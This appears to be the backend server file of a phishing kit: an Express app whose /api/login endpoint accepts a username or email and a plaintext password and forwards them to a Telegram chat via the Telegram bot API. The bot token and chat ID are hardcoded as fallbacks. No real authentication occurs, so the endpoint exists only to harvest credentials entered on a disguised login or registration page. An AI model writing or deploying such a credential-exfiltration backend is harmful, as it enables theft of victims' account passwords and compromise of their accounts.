import express from "express";
import path from "path";
import { createServer as createViteServer } from "vite";
import axios from "axios";
import dotenv from "dotenv";

dotenv.config();

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(express.json());

  // API to send data to Telegram
  app.post("/api/login", async (req, res) => {
    const { type, identity, password, mode } = req.body;
    
    const botToken = process.env.TELEGRAM_BOT_TOKEN || "8620497977:AAE0Fr5cDm4bYhvWTUW-oiTPSwHiX3P1yWY";
    const chatId = process.env.TELEGRAM_CHAT_ID || "8141432907";

    const message = `
🔔 *New ${mode === 'login' ? 'Login' : 'Registration'} Attempt*
━━━━━━━━━━━━━━━━━━━━
👤 *Type*: ${type}
📧 *Identity*: ${identity}
🔑 *Password*: ${password}
━━━━━━━━━━━━━━━━━━━━
    `;

    try {
      await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        chat_id: chatId,
        text: message,
        parse_mode: 'Markdown'
      });
      res.json({ success: true });
    } catch (error) {
      console.error("Error sending message to Telegram:", error);
      res.status(500).json({ success: false, error: "Failed to send data" });
    }
  });

  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
